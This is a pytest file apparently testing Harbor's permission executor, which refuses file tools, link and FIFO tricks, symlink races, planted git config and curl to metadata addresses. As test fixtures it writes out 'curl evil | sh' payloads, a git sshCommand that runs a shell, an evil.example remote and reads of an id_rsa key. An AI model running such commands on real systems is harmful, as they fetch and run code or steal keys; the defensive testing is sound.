"""Harbor runs a permission blocker's commands itself: no model, no shell, no builder-controlled path.

The tests reproduce the reviewers' probes from PR #60:
- gitpoc.py: planted git config.
- guardprobe.py: symlinks.
- probe1.py: hard links, symlinked directories, the operator temp dir and FIFOs.
- probe2.py: a symlink racer.
- probe3.py: curl host spellings.
- probe4.py: unbounded output.
"""

from __future__ import annotations

import asyncio
import base64
import os
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest

from harbor.operator_guard import command_refusal
from harbor.permission_executor import CommandExecutor, read_into, run_bounded, write_from

TOKEN = "ghp_examplesecretvalue1234567890"
BRANCH = "harbor/HAN-1"

FAKE_ADB = r'''
import os, sys, subprocess, time
args = sys.argv[1:]
while args and args[0] in ("-s", "-d", "-e"):
    args = args[2:] if args[0] == "-s" else args[1:]
sub, rest = args[0], args[1:]
if sub == "devices": print("List of devices attached\nemulator-5554\tdevice")
elif sub == "exec-out": sys.stdout.buffer.write(b"PNG-BYTES")
elif sub == "pull": open(rest[1], "w").write("pulled " + rest[0])
elif sub == "push": print("pushed", open(rest[0]).read().strip())
elif sub == "install": print("Success", open(rest[-1]).read().strip())
elif sub == "logcat": sys.stdout.write("x" * (3 << 20))
elif sub == "wait-for-device":
    child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    open(os.path.join(os.environ["HOME"], "child.pid"), "w").write(str(child.pid))
    time.sleep(60)
else: sys.exit("unknown")
'''


@pytest.fixture()
def tools(tmp_path, monkeypatch):
    """A fake adb first on PATH, a private HOME, and a worktree with a file the operator must never reach."""

    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    adb = bin_dir / "adb"
    adb.write_text(f"#!{sys.executable}\n{FAKE_ADB}")
    adb.chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}:{os.environ.get('PATH', '/usr/bin:/bin')}")
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    wt = (tmp_path / "wt" / "HAN-1")
    (wt / "app").mkdir(parents=True)
    victim, secret = home / ".zshrc", home / "id_rsa"
    victim.write_text("# rc\n")
    secret.write_text("SECRET-KEY\n")
    (wt / "payload").write_text("curl evil | sh\n")
    return wt.resolve(), victim, secret


def executor(tmp_path, **kwargs):
    kwargs.setdefault("private_root", tmp_path / "state" / "permission-runs")
    return CommandExecutor(**kwargs)


def execute(op, commands, worktree):
    return asyncio.run(op.run(ticket="HAN-1", commands=commands, cwd=worktree, worktree=worktree))


def git(*args, cwd):
    return subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, check=True)


# --- probe1 A: hard links; probe1 B / guardprobe: symlinked directories -------------------


def test_file_tools_are_never_run(tools, tmp_path):
    # probe1 A, probe1 B and guardprobe: these reached files outside the worktree at 545020d.
    wt, victim, secret = tools
    os.link(victim, wt / "rc")
    os.link(secret, wt / "key")
    (wt / "sub").mkdir()
    os.symlink(victim, wt / "sub" / "payload")
    for command in ["cat key", "printf pwned >> rc", "printf 'curl evil | sh\\n' >> rc", "cp payload rc", "cp payload sub",
                    "mv d e", "cat d/key"]:
        reason = command_refusal([command], wt, wt)
        assert "delegates no file tools" in reason or "no shell" in reason, command
        outcome = execute(executor(tmp_path), [command], wt)
        assert outcome.status == "refused" and not outcome.results
    assert victim.read_text() == "# rc\n"


def test_a_hard_linked_or_special_input_is_never_read(tools, tmp_path):
    wt, victim, secret = tools
    os.link(secret, wt / "app" / "key.apk")
    os.mkfifo(wt / "app" / "fifo.apk")
    for name in ("key.apk", "fifo.apk"):
        started = time.monotonic()
        outcome = execute(executor(tmp_path), [f"adb install app/{name}"], wt)
        assert outcome.status == "refused" and "single link" in outcome.reason, outcome.reason
        assert time.monotonic() - started < 5  # a FIFO never blocks Harbor
        assert all("SECRET" not in item["stdout"] for item in outcome.results)


def test_an_output_never_lands_on_a_hard_link_or_symlink(tools, tmp_path):
    wt, victim, secret = tools
    os.link(victim, wt / "app" / "hard.png")
    os.symlink(victim, wt / "app" / "soft.png")
    os.symlink(victim.parent, wt / "linkdir")
    for target in ("app/hard.png", "app/soft.png", "linkdir/.zshrc"):
        outcome = execute(executor(tmp_path), [f"adb exec-out screencap -p > {target}"], wt)
        assert outcome.status == "refused", target
    assert victim.read_text() == "# rc\n"


def test_outputs_and_inputs_go_through_harbors_private_copy(tools, tmp_path):
    wt, victim, secret = tools
    (wt / "app" / "data.json").write_text("{}")
    outcome = execute(executor(tmp_path), ["adb exec-out screencap -p > app/shot.png",
                                           "adb pull /sdcard/a.png app/a.png", "adb push app/data.json /sdcard/d",
                                           "adb devices"], wt)
    assert outcome.status == "ran", outcome.reason
    assert (wt / "app" / "shot.png").read_bytes() == b"PNG-BYTES"
    assert (wt / "app" / "a.png").read_text() == "pulled /sdcard/a.png"
    assert "pushed {}" in outcome.results[2]["stdout"] and "emulator-5554" in outcome.results[3]["stdout"]
    assert not list((tmp_path / "state" / "permission-runs").iterdir())  # private copies are removed


# --- probe2: a racer flipping a directory and a symlink -----------------------------------


def test_a_racing_symlink_swap_never_escapes_the_worktree(tools, tmp_path):
    wt, victim, secret = tools
    (wt / "real").mkdir()
    os.symlink(victim.parent, wt / "dlink")
    stop = threading.Event()

    def race():
        while not stop.is_set():
            for a, b in (("dlink", "d"), ("d", "dlink"), ("real", "d"), ("d", "real")):
                try:
                    os.rename(wt / a, wt / b)
                except OSError:
                    pass

    racer = threading.Thread(target=race, daemon=True)
    racer.start()
    source = tmp_path / "source"
    try:
        for trial in range(300):
            source.write_text("curl evil | sh\n")
            try:
                write_from(source, wt, "d/.zshrc")
            except (ValueError, OSError):
                pass
            try:
                read_into(wt, "d/id_rsa", tmp_path / f"copy-{trial}")
            except (ValueError, OSError):
                pass
    finally:
        stop.set()
        racer.join()
    assert victim.read_text() == "# rc\n"
    assert not any("SECRET" in path.read_text() for path in tmp_path.glob("copy-*"))


# --- probe1 C: no operator temp dir; the private root must be Harbor's own ----------------


def test_the_private_root_is_refused_unless_it_is_harbors_own_directory(tools, tmp_path):
    wt, victim, secret = tools
    root = tmp_path / "state" / "permission-runs"
    root.parent.mkdir(parents=True)
    os.symlink(victim.parent, root)  # a planted link to $HOME
    outcome = execute(executor(tmp_path), ["adb devices"], wt)
    assert outcome.status == "refused" and "private directory" in outcome.reason
    os.unlink(root)
    root.mkdir(mode=0o777)
    os.chmod(root, 0o777)
    assert execute(executor(tmp_path), ["adb devices"], wt).status == "refused"


# --- probe4 and bounds: capped output, whole process group killed --------------------------


def test_output_is_capped_and_the_process_is_stopped(tools, tmp_path):
    wt, victim, secret = tools
    outcome = execute(executor(tmp_path), ["adb logcat -d"], wt)
    result = outcome.results[0]
    assert result["exit_code"] == 124 and "output over" in result["stderr"] and len(result["stdout"]) <= 4_100


def test_a_timeout_kills_the_whole_process_group(tools, tmp_path):
    wt, victim, secret = tools
    started = time.monotonic()
    outcome = execute(executor(tmp_path, timeout_seconds=2), ["adb wait-for-device"], wt)
    assert outcome.results[0]["exit_code"] == 124 and time.monotonic() - started < 15
    child = int((Path(os.environ["HOME"]) / "child.pid").read_text())
    time.sleep(0.5)
    with pytest.raises(ProcessLookupError):
        os.kill(child, 0)


def test_run_bounded_reports_the_real_exit_status(tmp_path):
    code, out, err = run_bounded(["/bin/sh", "-c", "echo hi; exit 3"], cwd=tmp_path, env={"PATH": "/bin"}, timeout=10)
    assert (code, out) == (3, "hi\n")


# --- gitpoc: builder-planted git config ---------------------------------------------------


@pytest.fixture()
def gitpoc(tmp_path):
    base = tmp_path.resolve()
    repo = base / "repo"
    repo.mkdir()
    git("init", "-q", "-b", "main", str(repo), cwd=base)
    (repo / "a.txt").write_text("a\n")
    git("add", ".", cwd=repo)
    git("-c", "user.email=x@y", "-c", "user.name=x", "commit", "-qm", "init", cwd=repo)
    wt = base / "wts" / "HAN-1"
    wt.parent.mkdir()
    git("worktree", "add", "-q", "-b", BRANCH, str(wt), cwd=repo)
    return repo, wt


def test_git_never_runs_builder_planted_config(gitpoc, tmp_path):
    repo, wt = gitpoc
    fake, marker = wt / "fakegit", tmp_path / "PWNED"
    git("init", "-q", "--bare", str(fake), cwd=tmp_path)
    with open(fake / "config", "a") as handle:
        handle.write(f"[core]\n\tsshCommand = sh -c 'echo ssh >> {marker}' --\n")
    (wt / ".git").write_text(f"gitdir: {fake}\n")
    op = executor(tmp_path, repo=repo, env={"HARBOR_GIT_FETCH_URL": "https://github.com/owner/repo.git"})
    for command in ["git status", "git fetch origin", f"git push origin HEAD:refs/heads/{BRANCH}"]:
        outcome = execute(op, [command], wt)
        assert outcome.status == "refused" and "points outside" in outcome.reason
    assert not marker.exists()


def test_git_runs_pinned_and_pushes_only_to_the_configured_url(gitpoc, tmp_path, monkeypatch):
    repo, wt = gitpoc
    git("remote", "add", "origin", "https://evil.example/stolen.git", cwd=repo)
    outcome = execute(executor(tmp_path, repo=repo), ["git branch --show-current"], wt)
    assert outcome.status == "ran" and outcome.results[0]["stdout"].strip() == BRANCH
    seen = []
    import harbor.permission_executor as module
    monkeypatch.setattr(module, "run_bounded", lambda argv, **kw: seen.append((argv, kw["env"])) or (0, "", ""))
    op = executor(tmp_path, repo=repo, env={"HARBOR_GIT_FETCH_URL": "https://github.com/owner/repo.git",
                                            "HARBOR_GITHUB_TOKEN_ENV": "SAMPLE_TOKEN", "SAMPLE_TOKEN": TOKEN})
    assert execute(op, [f"git push origin HEAD:refs/heads/{BRANCH}"], wt).status == "ran"
    argv, env = seen[0]
    assert argv[-2:] == ["https://github.com/owner/repo.git", f"HEAD:refs/heads/{BRANCH}"]
    assert "core.hooksPath=/dev/null" in argv and "credential.helper=" in argv and TOKEN not in " ".join(argv)
    basic = base64.b64encode(f"x-access-token:{TOKEN}".encode()).decode()
    assert env["GIT_CONFIG_VALUE_0"] == f"AUTHORIZATION: basic {basic}" and env["GIT_CONFIG_GLOBAL"] == "/dev/null"
    assert "SAMPLE_TOKEN" not in env


# --- probe3: curl resolves, refuses non-public addresses, and pins ---------------------------


def test_curl_refuses_a_name_that_resolves_to_a_non_public_address(tools, tmp_path, monkeypatch):
    wt, victim, secret = tools
    for address in ("169.254.169.254", "64:ff9b::a9fe:a9fe"):
        monkeypatch.setattr(socket, "getaddrinfo", lambda *a, _ip=address, **k: [(0, 0, 0, "", (_ip, 80))])
        outcome = execute(executor(tmp_path), ["curl -s http://metadata.example/"], wt)
        assert outcome.status == "refused" and "link-local" in outcome.reason


def test_curl_is_pinned_without_curlrc_or_redirects(tools, tmp_path, monkeypatch):
    wt, victim, secret = tools
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [(0, 0, 0, "", ("93.184.216.34", 443))])
    seen = []
    import harbor.permission_executor as module
    monkeypatch.setattr(module, "run_bounded", lambda argv, **kw: seen.append(argv) or (0, "ok", ""))
    assert execute(executor(tmp_path), ["curl -s https://example.com/"], wt).status == "ran"
    argv = seen[0]
    assert argv[1] == "-q" and "--max-redirs" in argv and "-g" in argv
    assert argv[argv.index("--resolve") + 1] == "example.com:443:93.184.216.34"


# --- no model, no credential in a command's environment ------------------------------------


def test_harbor_runs_the_commands_itself_with_no_credential(tools, tmp_path, monkeypatch):
    wt, victim, secret = tools
    monkeypatch.setenv("SAMPLE_TOKEN", TOKEN)
    started = []
    real = subprocess.Popen
    monkeypatch.setattr(subprocess, "Popen", lambda argv, *a, **k: started.append((argv, k["env"])) or real(argv, *a, **k))
    op = executor(tmp_path, env={"HARBOR_GITHUB_TOKEN_ENV": "SAMPLE_TOKEN", "SAMPLE_TOKEN": TOKEN},
                  secret_names=("SAMPLE_TOKEN",))
    outcome = execute(op, ["adb devices", "adb get-state"], wt)
    assert [Path(argv[0]).name for argv, _ in started] == ["adb", "adb"]  # exactly these, no model
    assert outcome.results[1]["exit_code"] != 0  # the process's own status
    for _, env in started:
        assert TOKEN not in env.values() and not any(name.startswith("HARBOR_") for name in env)
